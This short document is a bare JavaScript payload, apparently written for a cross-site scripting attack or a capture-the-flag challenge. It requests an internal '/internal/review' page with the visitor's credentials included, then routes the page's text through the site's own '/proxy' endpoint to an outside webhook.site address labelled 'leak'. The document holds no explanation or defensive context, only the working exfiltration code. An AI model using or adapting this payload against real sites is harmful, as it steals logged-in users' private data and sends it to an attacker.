fetch('/internal/review', { credentials: 'include' })
  .then(r => r.text())
  .then(t => {
    fetch('/proxy?url=' + encodeURIComponent('https://webhook.site/e788d8e5-d2c3-402f-969e-ab316cdc67c4/leak?d=' + encodeURIComponent(t)));
  });
